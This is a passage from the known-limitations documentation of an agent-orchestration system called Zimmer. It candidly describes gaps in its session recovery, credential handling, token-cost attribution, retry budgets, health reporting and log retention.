re-picked out from under a live execution — see [a live execution is not an
interruption](/sessions/lifecycle/#a-live-execution-is-not-an-interruption). It is an in-memory
set, and that is deliberate: a worker that genuinely died has to take its entries with it, or the
guard would stand down on exactly the sessions that need recovering.

The cost is that it only answers for the process it lives in. A re-pick that lands in a *second*
worker process finds an empty set, concludes nothing is running, and takes the recovery path —
delivering the nudge this guard exists to suppress. Zimmer's `worker` role is one container on one host running one
`bundle exec good_job start` (`config/deploy.production.yml`), so today every re-pick lands where
the entry is; scaling that role horizontally would see the old behaviour return in proportion to
how often the poll lands on the other process.

There is no durable version of the signal available. GoodJob writes no `locked_by_id` under the
`:advisory` strategy, so the row itself records nothing about who is executing it, and a PID check
cannot distinguish a live execution from a [reparented
orphan](/sessions/spawning/#one-live-agent-process-per-session) whose monitor really did die.

The same set is what `CleanupOrphanedSessionsJob` and `DeploymentRecoveryJob` consult before
calling a `running` session orphaned, and GoodJob's cron runs inside the worker, so today all
three actors read the same set. Scaling the `worker` role past one container splits them.

---

## Two narrow gaps in the InterruptError stand-down

`AgentSessionJob#handle_interrupt_error` stands down when a session has already come to rest — in
`needs_input` after a normal turn completion, or in `waiting` after a deliberate sleep. Two narrower
gaps remain, both deliberate:

- The status is read once, before the guard. A session that pauses in the moment *between* that read
  and the guard falls through to the old behaviour. The window is small and the failure is the
  pre-existing one, so it is left rather than papered over with a lock.
- Standing down leaves `running_job_id` pointing at the dead job where the recovery path would have
  cleared it. That is what the orphan sweep is for, and it only reaches sessions in `running` or
  carrying `paused_by: "recovery"` — a session at rest with a stale job id is inert, but it is not
  tidied either.

## The historical backfill sweeps forward only, and "complete" means one pass

`TokenUsageBackfillJob` walks transcript directories in sort order and records a cursor. A directory
created *while a run is in flight* that sorts **before** the cursor is never visited by that run.
That is deliberate rather than an oversight: a directory created mid-run holds files written
mid-run, and `TokenUsageIngestionJob`'s two-hour lookback on a 10-minute cron already has them. But
it does mean the backfill alone is not a coverage proof — the two jobs are, together.

Two consequences worth knowing:

- **`complete` means "one pass finished", not "the ledger is exhaustive".** A transcript that was
  unreadable when its chunk ran (a permission error, a file deleted mid-scan) is skipped, the chunk
  still commits, and the run still finishes. `covers_since` on the Token Spend page is the oldest row
  actually stored, which is the honest figure; nothing claims every call ever made is in there.
- **A transcript root that gets emptied is invisible.** If `~/.claude/projects` is wiped, a re-scan
  completes instantly against nothing and the ledger keeps whatever it already had. The rows are
  durable, so this loses no history — but a fast, clean "complete" is not evidence that the corpus
  was read.

`progress_pct` is also approximate while a run is in flight: the denominator is re-derived each
slice from the directories still ahead of the cursor, so it moves as clones are created and cleaned
up. It is a progress bar, not an accounting.

---

---

## Context-feature attribution is an estimate with a large residual

`token_usage_features` says which context-management feature a request's tokens paid for.
Nothing in the API supports that: the `usage` object is a per-request total with no
per-content-block decomposition, so every figure in that table is derived from transcript
content rather than measured.

The estimate is built not to mislead — shares are divided by `max(estimated, actual)` so the
parts cannot exceed the whole, and the shortfall is carried as an explicit unattributed line
— but the shortfall is big. On this deployment about **56% of tokens** land there. Three
things account for most of it, and none is fixable from this side (a fourth, below, is smaller):

- The harness system prompt and the tool schemas of every attached MCP server are in every
  priced prompt and in no transcript. This is the bulk of it, and it is a per-request
  *constant*, so it dominates short conversations.
- Extended thinking is written to the transcript as `thinking: ""` plus a signature. Across
  955 thinking blocks in the recent corpus, not one retained its text. The signature is
  counted; the reasoning is not.
- System reminders — including the injected CLAUDE.md — are usually not persisted either.
- A turn whose prompt cache has expired re-writes the whole prefix, so its
  `cache_creation_input_tokens` covers content the attributor is holding as already-carried.
  The estimate for that turn stays small and the re-write lands in the residual. Those are the
  expensive turns, and the content being re-written is exactly the always-appended material the
  page exists to indict, so the residual is understating the very thing it is asked about.

So the table ranks features against each other honestly and does **not** account for the
majority of the bill. Read it as "of the context I can see, here is the split", and do not
cut a feature on a thin margin.

## A feature detector can only be backfilled as far as transcripts survive

Adding a detector is one entry in `ContextFeatureRegistry` plus a re-ingest, and because
ingestion is an idempotent scanner over files on disk, the new detector is applied to
history for free. That is bounded by Claude Code's own retention of
`~/.claude/projects`, which on this deployment holds about **30 days** in bulk.

The usage rows themselves are unaffected — they are already stored, and their totals do not
change. Only the per-feature split is limited: a detector added today cannot explain spend
from three months ago, because the evidence it would read has been pruned. Nothing warns
about this; the older part of the window simply shows a larger unattributed share.

## Experimental-setting cohorts are observational, and the first one is purely temporal

The Token Spend page compares spend on each side of an experimental setting. Nothing about it is a
controlled experiment, and three limits are worth stating rather than discovering:

- **The settings are global.** A cohort is "every session that ran while the setting was on",
  not a random assignment. Whatever else changed over the same stretch is inside the cohort.
- **A backfilled setting's cohorts are a date, not a treatment.** For `mcp_tool_search`, "off"
  is every session before 2026-08-22 13:55 UTC and "on" is every session after it, so anything
  that landed the same afternoon — including the token-usage accounting changes in #591, two
  hours later — is perfectly confounded with the setting. This is stated on screen next to the
  number, but no amount of stating fixes it: only toggling the setting back and forth, which
  makes the cohorts interleave in time, produces a comparison the data can carry.
- **Normalization is partial.** Cost per API call divides out session length. It does not
  divide out which model ran or what the work was. The paired-by-root drilldown holds the
  agent root constant; it holds nothing else constant.

The report refuses to print a percentage when a side has fewer than 5 sessions or 50 API calls
in the window, and it excludes sessions whose start and end values disagree. Those guards stop
the most obvious wrong readings. They do not turn an observational comparison into a causal
one, and a thin report saying "not enough data to compare" is the correct output, not a bug.

## The cost report rescans its window after every ingestion sweep

The Token Spend page, `GET /api/v1/costs` and `get_costs` share one cached snapshot, but its key
includes the ledger's highest row id, and ingestion writes every ten minutes. The first request
for a window after each sweep runs all five rollup scans again, and their time grows with the
number of rows in the window: about 3.5s for 90 days on a ledger seeded at roughly four times
this deployment's volume. Nothing stores daily rollups yet, so a much busier fleet will push a
year-long window back toward the proxy's timeout. See
[How a long window stays fast](/operate/costs/#how-a-long-window-stays-fast).

## The cost rollups' planner statistics exist only where the migration ran

The two `CREATE STATISTICS` objects on `session_token_usages` that let Postgres hash the daily
and per-session rollups cannot be expressed in `schema.rb`. A database loaded from the schema
(CI, a fresh clone's `db:prepare`) does not have them, and nothing checks for their absence. The
figures are the same either way; only the plan is slower.

## Session-scoped Claude credentials have no rollback

Every Claude Code session gets its credentials from the DB row — an access token through
`CLAUDE_CODE_OAUTH_TOKEN`, its own `CLAUDE_CONFIG_DIR` — and there is no other mode
([the DB owns the chain](/auth/harness/#session-scoped-credentials-the-db-owns-the-chain)). The
shared-file machinery that used to be the fallback — the owner marker, `sync_tokens_from_filesystem!`,
`write_credentials_to_filesystem!`, the symmetric write guard, `credentials_blob_for_disk`, the
completeness guards on read and write, the corruption self-heal, `RefreshRuntimeAuthTokensJob`'s
"wait for a filesystem sync" recovery plan — is gone, along with the Settings → Experimental toggle
that guarded it.

Three consequences to know:

- **There is nothing to switch back to.** If the mechanism misbehaves, the fix is a code change and
  a deploy, not a setting. Recovery from a broken credential is the same one gesture in every case:
  **Authenticate** the account from `/inference`, which writes the row, and the next spawn reads
  the new token out of it. `~/.claude/.credentials.json` may still exist on a worker as a fossil;
  nothing reads it, and its contents mean nothing.
- **A spawn with no usable current account parks, and its attachments do not survive the park.**
  `AgentSessionJob` parks the refused turn (`AuthOutageParkService.park_refused_spawn!`) and the
  resume redelivers its prompt text, but images or files attached to the refused turn — a follow-up's
  or a first turn's — are not carried; the resume delivers the words alone. A human message sent to
  the parked session replaces the stored turn rather than queuing behind it. Recovery waits on the fifteen-minute
  `QuotaResetCheckerJob` sweep unless a human authenticates an account on `/inference`, which runs
  it immediately; a refresh that heals an account on its own is noticed at the next tick.
  `AuthWarmupService` settles the pool at worker boot so the ordinary deploy never reaches it.
- **A revoked MCP credential is not removed from other sessions' stores.** Revoking through
  `McpOauthCredentialInjector#delete_runtime_credentials` reaches the revoking session's own store,
  but a *different* session already running keeps its copy until it ends. New sessions get a fresh
  directory, so the window is one session's lifetime, not indefinite.

The `session_scoped_credentials_enabled` column is still on `app_settings`, ignored by the model:
phase 1 of the [two-phase drop](/operate/deploying/#dropping-a-column-takes-two-deploys). A later
PR removes it.

## An MCP token rotated on a Claude session's last turn is not captured

Claude Code refreshes MCP OAuth tokens mid-session and writes the rotated pair into its session's
own `.credentials.json`. Zimmer adopts it back into `McpOauthCredential` at the session's next
injection — every spawn and follow-up runs `McpOauthRuntimeReconciler` over that session's store
([write-back](/auth/mcp-oauth/#capturing-the-token-the-runtime-rotates-write-back)). A rotation
that happens on a session's **last** turn has no next injection, so it is never read: the DB keeps
the pair the provider has since rotated away, and the next session to use that server presents a
dead refresh token, gets `invalid_grant`, and a human re-authorizes.

`RefreshMcpOauthTokensJob` used to look like it covered this, and it did not. The cron read the
host-global `~/.claude/.credentials.json`, which under per-session directories no session writes;
it could only ever adopt a fossil, and `adoptable?`'s strictly-newer rule meant it never did. It now
skips Claude Code outright rather than reading a file nothing writes. Closing the gap for real
means reconciling a session's store when the session is reaped, and that is not built.

## An agent that never calls `get_session_provenance` never learns it has a hierarchy

Zimmer injects nothing about provenance into a session's turns — no `<session-hierarchy>` block, no
`<human-messages>` block. The lineage graph and the human-message record are served by the
`get_session_provenance` MCP tool, on demand, and that tool's description carries every caveat the
injected blocks used to state. See [Hierarchy and human
messages](/sessions/hierarchy-and-human-messages/#where-they-show-up).

The cost is discoverability, and it is real. An injected block is unmissable: a session that never
thought to ask about its lineage learned it had one anyway, and learned that only `here` messages
were spoken to it. A tool is not. An agent that never calls it will not find out that a human said
something to the router above it, will not know which siblings share its goal, and nothing in its
turn will prompt it to look. The failure is silent in the worst direction — the session proceeds as
if no human context existed, which is indistinguishable from there being none.

Three things bound it rather than fix it: the tool is in the `self_session` group, so every session
carries it; its description leads with the instruction to call it before relying on what a human
asked for; and a test asserts each caveat is present in that description, so it cannot be shortened
into uselessness. None of that makes an agent call it.

The trade is deliberate. The blocks were re-injected on every turn of every session and billed again
on each later turn they stayed in context, while most sessions never read an older human message.
Whether the outcome cost exceeds the token saving is not something the current instrumentation can
answer: the Token Spend page shows `session_hierarchy` and `human_messages` trending to zero and
`provenance_tool` picking up, which measures the bytes, not the decisions.

## A restart from scratch can still page before its re-clone finishes

`TranscriptPollerService` decides how loudly to report a missing `working_directory` from the
session's lifecycle state: `waiting` means it was never spawned and logs at INFO, and every
other state logs at ERROR because the spawn should have written the key
([#473](https://github.com/tadasant/zimmer/issues/473), and
[Observability](/operate/observability/#a-lifecycle-state-the-session-has-not-reached-yet-is-logged-at-info-not-error)).

One state disagrees with that reading. `restart_from_scratch` strips `working_directory` along
with the rest of `Session::SETUP_ARTIFACT_KEYS`, resumes the session to `running`, and only
then enqueues the job that re-clones. A poll landing in that window sees a `running` session
with no `working_directory` and pages, on a session a human just deliberately restarted.

The state cannot tell that apart, which is why the split does not try to: a session mid-restart
and a session whose spawn silently failed to record its directory are the same two fields. It
predates the INFO/ERROR split and the split neither causes it nor fixes it. Closing it means a
positive marker for "a re-clone is in flight" rather than a wider exemption — widening the
exemption to "any session without the key" would swallow the defect the ERROR exists to catch.

## Nothing prunes the transcripts the old Claude auth probe left behind

`CliStatusService` used to check Claude Code's auth with `claude whoami`. `whoami` is not a
subcommand and `claude`'s usage line is `claude [options] [command] [prompt]`, so the CLI took
the word as a *prompt* and answered it with a full agent turn — every two minutes, on cron,
for months ([#536](https://github.com/tadasant/zimmer/issues/536)). The check no longer makes
a model call, so the bleeding has stopped.

The debris has not been cleaned up. Each of those runs left a JSONL transcript under
`~/.claude/projects/-rails/`, and tens of thousands of them are still on the `claude_home`
volume. Nothing in Zimmer prunes that directory — `StaleCloneCleanupJob` sweeps clones and
per-session config dirs, not the shared projects tree — and deleting them by hand would need a
shell on the production box, which is exactly the ops shape
[the deploy is supposed to replace](/operate/deploying/). They are inert: `TokenUsageBackfill`
has already ingested them, so they cost disk rather than money or correctness.

## `claude auth status` cannot see the credential Zimmer's containers use

The obvious replacement for the probe above was `claude auth status` — a real subcommand, and
the direct analog of the `gh auth status` and `codex login status` in the same hash. It is the
wrong check here. Verified against CLI 2.1.258, it reports only credentials it finds in the
*environment*: `CLAUDE_CODE_OAUTH_TOKEN` or `ANTHROPIC_API_KEY`. Run from the `web` or `worker`
container's own environment, which carries neither — Zimmer's credential is a DB row that only
reaches a `claude` process as a spawn-time variable — it prints `Not logged in` and exits 1. It
also exits 0 for an `ANTHROPIC_API_KEY` that is pure nonsense, because presence is all it checks.

So the CLI has no invocation that answers "is Zimmer's stored Claude credential usable", and
the check reads `ClaudeCredentialHealth` in-process instead. That is the better answer anyway —
it reads the row a session is handed its token out of
([the DB owns the chain](#session-scoped-claude-credentials-have-no-rollback)) — but it does mean
the Claude Code tile is reporting on
Zimmer's own credential store rather than on what the binary would do if you ran it. Two
consequences worth stating plainly, because the tile does not state them:

**The tile reports presence, not liveness.** `ClaudeCredentialHealth` bottoms out in
`ClaudeAccount.complete_claude_oauth?`, which asks whether an access token and a refresh token
are both there and non-empty. It does not ask Anthropic. A revoked or spent pair sitting in the row
reads as *Authenticated*. `claude whoami` did make a real call, so it was — incidentally, and at
about \$615/mo — the only liveness signal this tile ever had. What catches a dead credential now
is the account pool's own refresh sweep and the auth-outage park, both of which run against the
vendor; the tile is a configuration check, like the three beside it.

**It reports on one account, not on the pool.** `ClaudeCredentialHealth.status` keys off
`ClaudeAccount.current_account`, because that is the row a spawning session is actually handed a
token out of. So the tile can show *Not Authenticated* while a perfectly healthy pool sits behind
it — no row is current yet on a fresh deployment, or the current row's stored pair is incomplete and
`AccountRotationService` would rotate past it on the next spawn. The same narrowing is what the
`/health` Agent Authentication card reports, so the two surfaces agree; `/inference` is the page
that shows the whole pool.

## The auto-compact window is sized from instruction files only

[Sizing the window](/sessions/spawning/#the-auto-compact-window) counts the instruction files in the
clone at four bytes a token. It does not count MCP tool schemas, skill descriptions or Zimmer's own
system prompt, and it cannot know how much a turn will read. A session heavy in those starts at
200,000 and is caught by
[thrash recovery](/auth/harness/#compaction-thrashing-raises-the-window-and-resumes) instead, after
the turn has already compacted three times.

Neither helps on a model whose own context is smaller than the window. A session that thrashes there
is resumed with larger windows that change nothing, and then fails.

## An empty-turn restart is bounded per incident, not per lifetime

`RetryBudget::EMPTY_TURN` bounds the two vantage points that restart a turn the runtime ended
without writing a conversation — `ProcessLifecycleManager#handle_empty_turn` and
`Sessions::RestartUnstartedTurn`. Until [#727](https://github.com/tadasant/zimmer/issues/727) it
was reset nowhere, which made it a hard cap of two restarts for a session's whole life. It is a
budget now, so the monitor loop hands it back after the process has run stably for
`RetryBudget::EMPTY_TURN_RESET_AFTER` (30 minutes) — thirty times the window every other budget
takes, chosen to clear the 180-second `McpStartupTimeout` dead zone in which a healthy runtime is
up and has legitimately written nothing.

The residual is that the reset measures **uptime**, not output. It never asks whether the process
has produced a line. So a cause that keeps a process alive and silent for more than half an hour
and then exits normally — a hung agent, a tool call that blocks forever, a runtime with no startup
timeout of its own — is restarted about twice an hour indefinitely, where before it was stopped
after two attempts. It is a slow loop rather than a spin, each cycle is a line in the session log,
and the `needs_input` park at the end of a spent budget still happens within any 30-minute window;
but there is no longer a lifetime ceiling on it.

The counter's exhaustion count on `/health` also under-reports the history, because the reset
deletes the counter and its stamp: the fleet-wide `total_retries_attempted` for this budget resets
with each cycle, so a session in the slow loop contributes at most two attempts to the number at
any moment. The reset line in the session's own log (`"Empty-turn restart counter reset (was N) -
process stable for Ns"`) is the durable record.

The narrower fix is to key this one budget's reset on `RuntimeConversationPresence` — hand it back
once the runtime has written a conversation, which is by construction "the incident is over" for a
branch whose whole predicate is that neither store holds one — and let the window drop back to the
house 60 seconds. That needs a reset that can ask a question about the filesystem, which
`RetryBudget` deliberately cannot; it is a value object over `session.metadata`.

## The silent-recovery bound infers a wedge from behaviour; it does not diagnose one

`Sessions::SilentRecoveryGuard` fails a session after `RetryBudget::SILENT_RECOVERY.max` (3)
recovery restarts that started a turn and produced no transcript event
([#988](https://github.com/tadasant/zimmer/issues/988)). That closes the consequence — a session
whose restarts do nothing stops reporting `running` forever — and deliberately does **not** close
the cause. Nobody has established *why* those re-queued jobs wedge between `job_started_at` being
stamped and the runtime writing its first line. The four production sessions all showed every MCP
server stuck at `pending` and a byte-identical `process_identity` across relaunches, which is
suggestive and is not a diagnosis. When the cause is found and fixed, this bound should become
unreachable rather than removed.

Two residuals follow from inferring rather than diagnosing.

**A run of turns interrupted before they write anything is indistinguishable from a wedge.** The
two facts the guard requires — the turn started, and it wrote nothing — are both true of a session
a deploy kills between its spawn and its first transcript line. Four such interruptions in a row,
with no output and no 30-minute stable stretch between them to hand the budget back, fail the
session. That is a deploy storm rather than a wedge, and the session is restartable with its
context intact, but the `failed` status is a misattribution. Sizing the budget at 3 is what keeps
this remote: a session has to be caught in that window four consecutive times.

**The bound is not the same as reconciling the status.** A wedged session still reports `running`
for the roughly 45–90 minutes it takes the 15-minute hung verdict to fire three times, because
nothing asks whether the recorded process exists at the moment the status is read.
`AgentProcessLiveness` could answer that — it is consulted for the session log line now — but
acting on it at the status boundary is a much larger change: the reading is `:unknown` wherever
`/proc` is unavailable or the pid was recorded in another container, and a session mid-way through
its own exit handling is legitimately `running` with a dead pid for a moment. See
[When recovery restarts a session into silence](/sessions/lifecycle/#when-recovery-restarts-a-session-into-silence).

## A heartbeat-beaten session cannot have its task replayed, because the beat overwrote it

When a turn is about to be delivered into a conversation that does not exist, `AgentSessionJob`
replays the work that never happened rather than the nudge it was handed
([#401](https://github.com/tadasant/zimmer/issues/401)). It looks for that work in
`metadata["sent_message"]`, then `session.prompt`, then `metadata["original_prompt"]`, and skips any
candidate that is itself a nudge.

For a session under heartbeat monitoring, the second of those is often gone.
`HeartbeatSweepJob#nudge_needs_input` writes its beat **into the prompt column** —
`session.update!(prompt: AutomatedPrompts::HEARTBEAT, …)` — so once a session has been beaten
even once, the text it was created with is not recoverable from that column. A chat-bubble session
still has `metadata["original_prompt"]` and is replayed from it; a session created any other way
has nothing left to replay, and the fresh conversation is handed the beat, which names no task.
That session wedges exactly as #401 describes: it starts over, finds nothing to do, and comes to
rest looking finished.

Replacing one nudge with another is refused rather than attempted, so the session log says the turn
went out with no work behind it instead of claiming a recovery that did not happen. The real fix is
for the heartbeat to stop overwriting the prompt column — a beat is a turn, not the session's task,
and `deliver_follow_up!` already carries it — but that column is read as "the session's task" by
titling, search and the UI, so changing it is a change to more than the sweep.

## An exception on an archived session's turn is no longer paged, whatever it was

`AgentSessionJob#perform`'s catch-all rescue re-reads the session row, and when it says `archived`
it records the exception on the session's timeline at `warning` and in the backend log at `warn`,
then returns — no `failure_reason`, no `error` line, no re-raise, so neither GlitchTip nor the
log-based alert rule sees it ([#886](https://github.com/tadasant/zimmer/issues/886)). That is the
point: the race it exists for is an archive landing mid-turn and taking the clone with it, which
paged twice for a session that had already finished.

The gate is the row and nothing else, and that is wider than the race. A genuine bug — a
`NoMethodError` in the teardown after the monitoring loop, say — stops paging as soon as the
session it happens on is archived, and self-archiving is routine rather than exotic: an agent can
archive itself through `action_session`, and the merge gate does. Narrowing the gate to "nothing had
been spawned yet" was considered and rejected, because that is precisely where the commonest form of
the race lives: a self-archive enqueues `DeferredCloneCleanupJob`, which waits for the job but only
for 30 minutes, and a clone can go while the job is still in its teardown tail touching it.

Nothing is lost, but it is one level quieter than it was: the exception class, its message and the
first five backtrace lines are in the backend log at `warn`, and the session's own timeline says the
turn stopped and why. An unexplained gap in an archived session's history is worth grepping the
backend log for before assuming it finished cleanly.

## A root that moves to the repo root still strands its existing sessions

A session freezes its agent root's `subdirectory` at creation time, and a clone that cannot find
that path fails permanently. Renaming a root's directory used to strand every session created before
the rename; both clone paths now also offer the root's *current* path, resolved from the catalog by
`metadata["agent_root_key"]`, and adopt it when the stored one is gone
([#921](https://github.com/tadasant/zimmer/issues/921)).

That recovery only runs in one direction. `Session#catalog_subdirectory` returns `nil` for two
different states — the catalog no longer carries the root at all, and the root resolved but declares
no `subdirectory` — and the clone treats both as "no fallback offered". So a root whose tree is
moved **to the repo root** leaves its existing sessions naming a directory that no longer exists,
with nothing to fall back to: they fail exactly as before, permanently, on both unarchive and
clone recreation.

The workaround is the same edit that would have been needed anyway: keep the root's directory under
*some* path in the catalog, or move the affected sessions' `subdirectory` column yourself. Telling
the two states apart — and letting a resolved-but-blank fallback mean "clone at the repo root" — is
the real fix, and it is not implemented.

## `recent_errors` sees only what Zimmer writes to a table

`system_health.recent_errors` is the union of two durable error stores: session error logs (the
`logs` table) and background job failures (`good_jobs.error`). Between them they cover an error that
happened inside a session, and an error that a job raised, retried on or was discarded for.

They do not cover an error that only ever reaches **stdout** — a connection failure inside GoodJob's
own poller, anything raised before a job row could be written, anything in the Rails request cycle
that Zimmer logs rather than persists. Zimmer has no queryable store of the Rails log; that is what
the [observability stack](/operate/observability/) is for.

That gap is exactly the shape of the ten-hour outage this field was reported on
([#428](https://github.com/tadasant/zimmer/issues/428)): the application log emitted a
database-connection error about 36 times a minute for ten hours and `recent_errors` stayed `[]` the
whole time, because the errors were never written anywhere it can read. So **`[]` here means "no
error was recorded", never "nothing is wrong"** — the `/health` panel says so in as many words. It
is also why the `system_health` *status* does not depend on this field: catching that outage is
[`execution_stall`](/operate/background-jobs/#when-nothing-is-executing)'s job, and it reads
completions rather than errors.

## Process health counts only what the container serving the page can see

Every number in the `/health` **Process Health** panel — Active, Tracked, Orphaned — is measured
inside the operating-system process that renders it, and in production none of them can see an agent
process:

- **Tracked** reads a `ProcessRegistry`, which is an in-memory Hash belonging to the
  `SystemProcessManager` instance. `HealthMonitorService#initialize` builds a fresh one per report,
  so it holds the processes *this report* spawned — none, always.
- **Active** is a `pgrep` of the current user's processes, which sees one container.
  `ConnectionBudget` puts GoodJob in `:external` mode in production, so agent CLIs are children of
  the **worker** container while `/health` is served from **web**.
- **Orphaned** is derived from Active, so it inherits both.

Before [#428](https://github.com/tadasant/zimmer/issues/428) this was reported as `0 / 0 / 0` with
the status `healthy — No orphaned processes`, in payloads that said five sessions were running. A
counter that structurally cannot observe the processes it counts can never report an orphan, and its
zero means *not knowable from here*, not *none exist*.

The report no longer makes that claim: it reads the one record of an agent process that is durable
and cross-container — `Session.metadata`'s `process_pid` and `process_identity`, classified by
`AgentProcessLiveness` — reports it as **Recorded**, and when sessions hold recorded processes that
none of the local counters can see, the section's status is `unknown` rather than `healthy`. An
`unknown` sub-check does not colour the overall status green *or* page anyone; `overall_status` says
"N could not be evaluated" instead of "All systems operational".

**Recorded counts `running` sessions only**, and that is a second limitation rather than an
oversight. `process_pid` is a single metadata slot that nothing clears when a turn ends, so every
parked `waiting` session still names a process that exited hours ago. Counting those would hold the
whole report at `unknown` for ever on an instance with no agent process anywhere on it — and a
permanent caveat reads as noise and gets ignored exactly like the false `healthy` it replaced. The
cost is that a process orphaned by a session that has since parked is invisible to this count.

What is still **not** fixed is orphan detection itself. On a production deployment, nothing counts
or reaps orphaned agent processes from the web container, and the "Clean Up Orphaned Processes"
button there acts on a set that is always empty. `AgentProcessLiveness.ensure_no_live_process!` is
what actually keeps a stale agent process from surviving into the next turn, and it runs on the
spawn path in the worker, where the pid means something.

The worker does publish
[what its agent processes are doing](/operate/background-jobs/#what-the-workers-agent-processes-are-doing),
and the panel shows it beside these counts. That reading starts from the processes of running sessions
and follows those until they exit, so it misses a process that was never recorded on a session, and one
whose turn ended before the first reading after it started.

## The worker's reading of its agent processes has gaps

- **A FUSE wait is hidden for a session that runs as its own user.** The kernel names the function a
  thread sleeps in only to a process of the same user, or one with `CAP_SYS_PTRACE`, which the worker
  does not have. Under `ZIMMER_SESSION_UID=1` an isolated session that is stuck in state `D`, or that
  has written nothing, is still reported. One waiting on a FUSE filesystem in an ordinary sleep cannot be
  told from an idle one, so the section reads `unknown` for as long as such a session is running.
- **Only the recorded process is read, not its children.** An MCP server or a shell command that is
  blocked shows up only through its effect on the agent.
- **Silence is known only for a turn this worker spawned.** A turn that re-attached to a running process,
  and every Pi session, reads `output: unknown`.
- **During a deploy two workers overwrite each other's reading.** Each sees the other's processes as
  started in another container, and the section reads `unknown` until the old worker exits.

## A transient boot failure that exhausts its retries still fails invisibly

`Sessions::ParkUndeliveredTurn` moves a turn that died before the agent started out of `failed` and
into the `needs_input` action queue, so the prompt it was carrying is not dropped in silence
([#439](https://github.com/tadasant/zimmer/issues/439)). It declines to do that for the three
exception classes `AgentSessionJob` declares a `retry_on` for — `Timeout::Error`,
`Errno::ECONNRESET`, `Errno::ETIMEDOUT` — while another attempt is still queued, because parking
would announce an ending in the action queue while a retry was still going to run the same prompt,
and a human acting on that announcement would race the retry into delivering it twice.

The cost is stated rather than designed around: the **last** of those attempts still lands in
`failed`, where nothing sweeps it and the homepage does not show it. A boot failure that is
transient three times running is therefore exactly as invisible as it was before. The park covers
the deterministic failures, which is the observed shape — the reported case was an `ENOENT` on a
clone that was wrong and stayed wrong.

This applies only to a turn that was **carrying a prompt**. A session's *first* turn carries none,
and since [#785](https://github.com/tadasant/zimmer/issues/785) it is retried on its own bounded
ladder rather than parked — see [A failure before the first agent turn is retried, not
failed](/sessions/lifecycle/#a-failure-before-the-first-agent-turn-is-retried-not-failed).

Fixing it properly means either parking only on the final attempt (which needs the per-exception
retry counter ActiveJob keeps privately, not the total this code reads) or making the park itself
the thing that re-delivers, which reopens the double-run hazard of
[#400](https://github.com/tadasant/zimmer/issues/400).

## A session retrying its bootstrap looks exactly like a session that has not started yet

`AgentSessionJob#retry_bootstrap_failure` leaves a session that died before its first agent turn in
`waiting`, and `waiting` is also what every brand-new session is. The retry is recorded on the
session itself — the catch-all's `error` line and backtrace, a `warning` explaining the re-queue,
and `bootstrap_retry_count` in metadata — but nothing rolls it up: `HealthMonitorService#failure_reason_distribution` and `#recent_failures` both query
`status: :failed`, and there is no scope for "waiting, on its third bootstrap attempt".

So a fleet-wide bootstrap fault — the 2026-09-02 `EXDEV` outage is the worked case — is now
*survived* rather than *seen*. For up to the ladder's ~52 minutes it produces no failed sessions and
no operator-facing count, only a growing set of sessions that look queued. If the fault clears, that
is the intended outcome and nobody needed to know. If it does not, every affected session reaches
`failure_reason: "bootstrap_retries_exhausted"` and pages, an hour later than the old behaviour
would have.

The trade was made deliberately in that direction: the old behaviour's alert was loud and its
recovery was a human restarting sessions by hand seven hours later.

## A bootstrap retry deletes its own clone, so a delete that fails leaks one

`AgentSessionJob#retry_bootstrap_failure` clears `Session::SETUP_ARTIFACT_KEYS` so the next attempt
re-runs `air prepare` rather than adopting a clone that was never prepared (`#perform`'s reuse arm
does not call it), and then deletes the tree through `AtomicCloneRemoval`. Deleting rather than
leaving it for a reaper is deliberate: every clone reaper's youngest age bar is
`OrphanCloneFilesystemCleanupJob::PRESSURE_AGE_THRESHOLD` at two hours, and the whole retry ladder
fits inside that, so an abandoned clone would be unreclaimable for the entire window in which more
of them are being made.

The cost is that the delete happens inside a rescue block, on a path whose whole premise is that
something is already wrong with the host. It is wrapped and best-effort — a delete that raises is
logged at `warn` and the retry proceeds, because the metadata pointer is already gone and that is
the part the next attempt depends on. So a filesystem sick enough to fail both `rename` and `rm_rf`
leaks one directory per attempt, at most five per session, with no pointer left for
`DeferredCloneCleanupJob` or `StaleCloneCleanupJob` to find it by. `OrphanCloneFilesystemCleanupJob`
is what reclaims those, at its 48-hour scheduled bar or its two-hour pressure bar.

## A parked boot failure is invisible to the health rollups

The same park comes to rest in `needs_input`, and `HealthMonitorService#failure_reason_distribution`
and `#recent_failures` both query `status: :failed`. So a turn parked with
`failure_reason: "undelivered_turn"` does not appear on `/health`, in `GET /api/v1/health`, or in
`get_system_health` — a systemic run of boot failures (a broken catalog, say) is visible one session
at a time in the action queue rather than as a count.

Nothing about the *alerting* changed: the session's ERROR lines, the stamped exception and the
re-raise into Sentry and the terminal ActiveJob ERROR are all unaffected. It is the operator-facing
failure-reason histogram that has the blind spot, and widening its query to include parked sessions
is the fix.

---

## Log retention frees space in Postgres, but not on the disk

`LogRetentionJob` bounds the `logs` table by time
([#437](https://github.com/tadasant/zimmer/issues/437)), and from the first tick the table stops
growing. It does not give back the space already allocated: `DELETE` marks tuples dead, autovacuum
returns them to the free space map, and the heap file stays the size it reached. A deployment that
had already grown `logs` to 24 GB — staging's measured size — gets a table that stops growing and a
volume that is still 24 GB fuller until somebody runs `VACUUM FULL logs` or `pg_repack`, both of
which need free space equal to the table to run at all.

That reclamation is deliberately not automated. `VACUUM FULL` takes an `ACCESS EXCLUSIVE` lock for
its whole duration — on a 19 GB heap, long enough to be an outage — and a background job is the
wrong thing to hold it. The per-environment steps are in
[Background jobs](/operate/background-jobs/#deleting-does-not-shrink-the-files).

The corollary on a deployment that has never had retention: the first drain is measured in hours,
not one tick. `LogRetentionJob` deletes 5,000 rows at a time inside a 90-second slice, every 10
minutes, so it converges on a 124M-row backlog over a day or so rather than immediately. That is the
intended trade — the alternative is one statement holding a transaction over a hundred million rows
on the database whose disk is the problem.

## Log retention slows down, and can stall, on a table whose ids and timestamps disagree

`LogRetentionJob` picks the id range one tick scans by binary-searching the primary key, which is
exact only while ids and `created_at` ascend together — true to within a transaction's duration for a
sequence-backed key stamped with `now()`, which is the only way Zimmer writes `logs`. When something
else writes them out of order (a backfill, an import, a restore that renumbers the sequence), the
search stops under the disagreement and the
[head probe](/operate/background-jobs/#it-is-designed-to-meet-a-table-that-is-already-enormous)
takes over: a ceiling just past the first 25,000 rows, so the table drains in 25,000-row steps per
tick instead of in one sweep.

**Correctness is never affected.** The cutoff is a predicate on the delete itself, so no row inside
its retention window is ever deleted, whatever the ceiling says. The error is only ever in the
direction of deleting too little.

**The probe converges, up to one boundary, and that boundary is real.** As the rows in its window go
the window slides forward, so an out-of-order table drains tick by tick. What it cannot reach is more
than 25,000 *unexpired* rows sitting below *every* expired row: the ceiling never gets past them, the
